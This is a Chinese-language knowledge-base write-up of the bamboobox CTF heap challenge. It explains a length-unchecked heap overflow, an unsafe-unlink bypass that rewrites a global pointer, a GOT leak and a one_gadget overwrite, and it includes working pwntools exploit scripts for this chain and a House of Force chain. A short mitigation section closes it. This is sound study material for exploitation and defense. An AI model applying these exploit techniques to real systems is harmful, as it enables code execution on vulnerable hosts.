---
id: binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget
title: 堆溢出 + unsafe unlink 检查自指绕过（bamboobox）：change 按用户新长度覆写相邻 chunk 头伪造 chunk，free 触发 unlink 把全局 itemlist 指针改成 ptr-0x18，读 atoi@got 泄露后写 onegadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: bamboobox-change-overflow-unsafe-unlink-selfref-global-ptr-got-onegadget
tags:
- pwn
- heap
- unlink
- unsafe-unlink
- unlink-check-bypass
- fake-chunk
- heap-overflow
- glibc-2.23
- got
- atoi-got
- onegadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:25:54+08:00'
  notes: 已对照原文与 46 张截图核对：change_item 按新长度 read 的溢出、itemlist[0] 槽 0x6020c8 自指 FD=0x6020b0/BK=0x6020b8、free 后 itemlist[0]=0x6020b0、atoi@got onegadget 及 House of Force 备选 exp 均一致；已把原文写错的 BK=FD+0x10 更正为 BK=FD+8。原文未标注受影响版本。
url: /docs/binary/pwn/heap/binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget/
draft: false
kb_aliases:
- bamboobox
- unsafe unlink 检查绕过
- fd=ptr-0x18 bk=ptr-0x10
- unlink 自指
- 堆溢出 unlink 改全局指针
- itemlist 指针劫持
- atoi@got onegadget
---

## 一句话结论

菜单堆题 `change_item` 让用户重新输入条目长度并按该长度 `read` 到原 chunk 上（不校验是否超出原分配大小）→ 可堆溢出：在 chunk0 用户区伪造一个 chunk（`size=0x81`），把下一块 chunk1 的 `prev_size` 改成 `0x80`、`size` 改成 `0x90`（清掉 PREV_INUSE），再取 `fd = ptr-0x18`、`bk = ptr-0x10`（ptr 为全局 `itemlist` 里保存 chunk0 用户地址的那个指针槽），使 unlink 完整性检查 `FD->bk == P && BK->fd == P` 自指通过；`free(chunk1)` 触发向后合并 unlink 后 `itemlist[0] = ptr-0x18`，此后编辑 0 号条目即任意写：把 `itemlist[0]` 写成 `atoi@got`、打印 0 号条目泄露 atoi 地址，再把 `atoi@got` 写成 onegadget，菜单 `atoi` 转换输入时命中 onegadget 起 shell。

## 原理

- **溢出点**：`add_item` 读长度 `v2`，`malloc(v2)`，再 `read(0, qword_6020C8[2*i], v2)` 并存长度 `itemlist+4*i = v2`；`change_item` 取索引后**重新读一个长度 `v0`** 并 `read(0, qword_6020C8[2*v2], v0)`（末尾 `*(ptr+v0)=0`），完全不对比原分配长度——给一个比原 chunk 大的 `v0` 就形成可控堆溢出（结构与 `add` 相同的「指针数组 + 长度数组」菜单）。
- **伪造 chunk**：申请两个 0x80 chunk（实际 size 0x90）。在 chunk0 的数据区写 fake chunk 头：`p64(0)+p64(0x81)`（prev_size=0, size=0x81），随后 `p64(FD)+p64(BK)`，中间填 0x60 个 'a'，最后 `p64(0x80)+p64(0x90)` 落到 chunk1 头部——`prev_size=0x80` 指向 fake chunk（chunk0 数据区），`size=0x90` 的 PREV_INUSE 位为 0，表示前一块空闲。
- **unlink 检查自指 bypass**：glibc 的 `unlink(P, BK, FD)` 在写回前检查 `if (FD->bk != P || BK->fd != P) malloc_printerr("corrupted double-linked list")`。64 位下取一个全局指针变量 `ptr`，其值恰为伪块 P 的用户地址（本例 `itemlist[0]` 槽在 0x6020c8，保存 chunk0 用户地址 0xf4d030=P）。令 `P->fd = FD = ptr-0x18`、`P->bk = BK = ptr-0x10`，则 `FD->bk = *(FD+0x18) = *(ptr) = P`、`BK->fd = *(BK+0x10) = *(ptr) = P`，两处检查都通过。
- **unlink 写回效果**：通过检查后执行 `FD->bk = BK`（`*(ptr) = ptr-0x10`）、`BK->fd = FD`（`*(ptr) = ptr-0x18`），同一槽最终被写成 `ptr-0x18`——于是 `itemlist[0]` 指向 `ptr-0x18` 的 0x6020b0 处。
- **任意写与泄露**：`change(0, ..., 'a'*24 + p64(atoi_got))` 从 `ptr-0x18` 起写 24 字节到 `ptr`（0x6020c8），把 `itemlist[0]` 改成 `atoi@got`；`show` 打印 0 号条目即 `printf("%d : %s", 0, *(atoi_got))` 读到 atoi 的 libc 地址；再 `change(0, 0x10, p64(onegadget))` 直接写到 `atoi@got`；主循环用 `atoi(&buf)` 处理菜单选择，菜单项 5（exit）时输入会经 atoi 被调用 → onegadget。
- **保护**：Partial RELRO（GOT 可写）、No PIE（0x400000，全局 itemlist/GOT 固定）、Canary、NX。
- **另一条链**：同一题的堆溢出也可走 House of Force——`change(0, 0x70, 'a'*0x60 + p64(0) + p64(0xffffffffffffffff))` 改大 top chunk 的 size，再 `malloc(-160)`、`malloc(0x20, p64(magic)*2)` 把 bss 的 `magic` 函数地址覆盖到 `hello_message` 指针上触发 catflag（原文 exp 亦给出，未展开调试）。

## 触发条件

- 菜单堆题中「修改」功能按用户新输入的长度重新 read 到原 chunk，不设 `new_len <= old_len` 校验（存在堆溢出）。
- 全局数组保存每条目的指针（NULL 或指向 chunk 用户地址），该指针槽地址固定且其值恰为伪 chunk 的起始地址（满足自指条件 `*(ptr)==P`）。
- glibc 有 `FD->bk == P && BK->fd == P` 检查但可被 ptr-0x18/ptr-0x10 自指绕过（classic unsafe unlink 手法，如 glibc 2.23 一类）；No PIE + Partial RELRO 使全局指针与 GOT 地址固定。
- 能 `free` 相邻 chunk 触发向后合并（number 计数等前置检查可满足），且存在可被 `atoi` 等函数指针已覆写 GOT 触发的调用点。

## 利用步骤

1. `checksec` 确认 amd64 No PIE / Partial RELRO / Canary / NX；反汇编确认 `change_item` 重新读长度且不校验。
2. `malloc(0x80,'aaaa')`、`malloc(0x80,'bbbb')` 得到 chunk0/chunk1（size 均为 0x90）。留意图 14：`itemlist[0]`（0x6020c8）值为 chunk0 用户地址。
3. `FD = 0x6020c8 - 0x18`（= 0x6020b0），`BK = FD + 8`（= ptr - 0x10 = 0x6020b8）；构造 `py1 = p64(0)+p64(0x81)+p64(FD)+p64(BK)+'a'*0x60+p64(0x80)+p64(0x90)`，`change(0, 0x90, py1)` 写入（溢出改 chunk1 的 prev_size/size）。
4. `free(1)` 触发向后合并 unlink；windbg/gdb 可见 `itemlist[0]` 由 0xf4d030 变为 0x6020b0（ptr-0x18），chunk1 与 top 合并（0x20fd1，原文单块场景）。
5. `change(0, len, 'a'*24 + p64(atoi_got))` 改写 `itemlist[0] = atoi@got`；`show`（菜单 1）输出 atoi 的 libc 地址。
6. 计算 `one_gadget = atoi_addr - libc.symbols['atoi'] + 0xf02a4`；`change(0, 0x10, p64(one_gadget))` 写 `atoi@got = one_gadget`。
7. 菜单输入 5（exit），`atoi` 被调用 → onegadget 起 shell（原文截图 `ls` 成功）。

## PoC

```python
# 原文 exp 关键片段（amd64, No PIE, Partial RELRO）
malloc(0x80, 'aaaa'); malloc(0x80, 'bbbb')
FD = 0x6020c8 - 3*8        # itemlist[0] 槽 - 0x18
BK = FD + 8                 # - 0x10
py1 = p64(0) + p64(0x81) + p64(FD) + p64(BK)
py1 += 'a'*0x60
py1 += p64(0x80) + p64(0x90)   # chunk1 的 prev_size / size（清 PREV_INUSE）
change(0, 0x90, py1)
free(1)                        # 触发 unsafe unlink → itemlist[0] = 0x6020b0

py2 = 'a'*24 + p64(elf.got['atoi'])
change(0, len(py2), py2)       # itemlist[0] → atoi@got
puts()                          # show，泄露 atoi 地址
atoi_addr = u64(ru('\x7f')[-6:].ljust(8, '\x00'))
onegadget = atoi_addr - libc.symbols['atoi'] + 0xf02a4
change(0, 0x10, p64(onegadget)) # atoi@got = onegadget
exit()                          # 菜单 atoi(choice) → onegadget
```

```python
# 同题 House of Force 替代链（原文另一 exp）
malloc(0x60, 'aaaa')
py1 = 'a'*0x60 + p64(0) + p64(0xffffffffffffffff)  # 改大 top chunk size
change(0, 0x70, py1)
malloc(-160, 'bbbb')           # 负数 size 推进 top 到 magic 附近
malloc(0x20, p64(magic)*2)     # 覆盖 hello_message 指针为 magic
```

## 变体与关联

- 同「unlink 检查自指」手法：[[binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system]]（off-by-one 清 PREV_INUSE，FD/BK 取 description 指针槽-0x18/-0x10，写自己的结构体）、[[binary-pwn-heap-size-zero-underflow-read-loop-unlink-got]]（长度 0 读取循环下溢造成堆溢出，同一 unlink→GOT→atoi/system 链）。
- 同「改全局数组指针 → GOT」链：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]（固定 read 0x200 溢出，chunks 数组改到 GOT，free@got=puts@plt 泄露 → system）。
- 其它 unlink 读 GOT/改 size：[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]、[[binary-pwn-heap-heap3-negative-size-fastbin-unlink-puts-got-shellcode]]。
- 变体：把 `atoi@got=onegadget` 改为 `free@got=system` 或 `__free_hook=one_gadget` 亦可；House of Force 变体可绕开 unlink 直接改 top chunk 打 bss 中的函数指针。
- 边界：需要能溢出覆盖下一 chunk 头；若程序校验 `v0<=原大小`、有 safe-link、或 `*(ptr)!=P` 无法满足自指，则本链不成立；原文环境为 glibc 2.23 类旧版本（unlink 检查存在但无 2.29+ 的 size/prev_size 一致性校验和 tcache 玩法）。

## 检测与防御

- 修复：`change` 记录并强制 `new_len <= 分配大小`；对写长度做截断；结构体用索引/ID 而非裸指针；free 后置空；开启 PIE + Full RELRO。
- 检测信号：`itemlist`/全局指针数组附近被写入 0x6020xx 一类地址；chunk 头 `size` 被改成非对齐/异常值（0x90）；unlink 在非 free 路径被触发；GOT 项在运行期被改写；`atoi@got` 被写成 libc 地址；异常进程解析到 `one_gadget` 偏移。
- 加固：升级 glibc（2.29+ 的 prev_size 一致性检查、safe-linking）；启用 ASLR/PIE/Full RELRO；`malloc_printerr` 日志告警 "corrupted double-linked list"。
